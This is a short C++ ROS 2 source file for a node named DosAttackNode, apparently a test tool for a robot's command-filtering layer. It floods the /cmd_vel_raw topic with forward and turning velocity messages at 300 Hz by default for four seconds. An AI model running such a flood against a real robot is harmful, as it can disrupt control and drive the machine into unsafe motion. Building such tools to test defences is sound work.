// SPDX-License-Identifier: Apache-2.0
// Copyright (C) 2026 Yama Narendra Reddy

#include <geometry_msgs/msg/twist.hpp>
#include <rclcpp/rclcpp.hpp>

#include <chrono>

class DosAttackNode : public rclcpp::Node {
public:
    DosAttackNode() : Node("dos_attack_node") {
        declare_parameter("frequency_hz", 300);
        declare_parameter("duration_sec", 4.0);

        const int freq = std::max(10, static_cast<int>(get_parameter("frequency_hz").as_int()));
        duration_sec_ = get_parameter("duration_sec").as_double();
        pub_ = create_publisher<geometry_msgs::msg::Twist>("/cmd_vel_raw", 10);
        start_ = std::chrono::steady_clock::now();

        const auto period = std::chrono::microseconds(1000000 / freq);
        timer_ = create_wall_timer(period, [this]() {
            const double elapsed =
                std::chrono::duration<double>(std::chrono::steady_clock::now() - start_).count();
            if (elapsed > duration_sec_) {
                timer_->cancel();
                rclcpp::shutdown();
                return;
            }
            geometry_msgs::msg::Twist msg{};
            msg.linear.x = 0.25;
            msg.angular.z = 0.1;
            pub_->publish(msg);
        });
    }

private:
    rclcpp::Publisher<geometry_msgs::msg::Twist>::SharedPtr pub_;
    rclcpp::TimerBase::SharedPtr timer_;
    std::chrono::steady_clock::time_point start_;
    double duration_sec_{4.0};
};

int main(int argc, char** argv) {
    rclcpp::init(argc, argv);
    rclcpp::spin(std::make_shared<DosAttackNode>());
    rclcpp::shutdown();
    return 0;
}
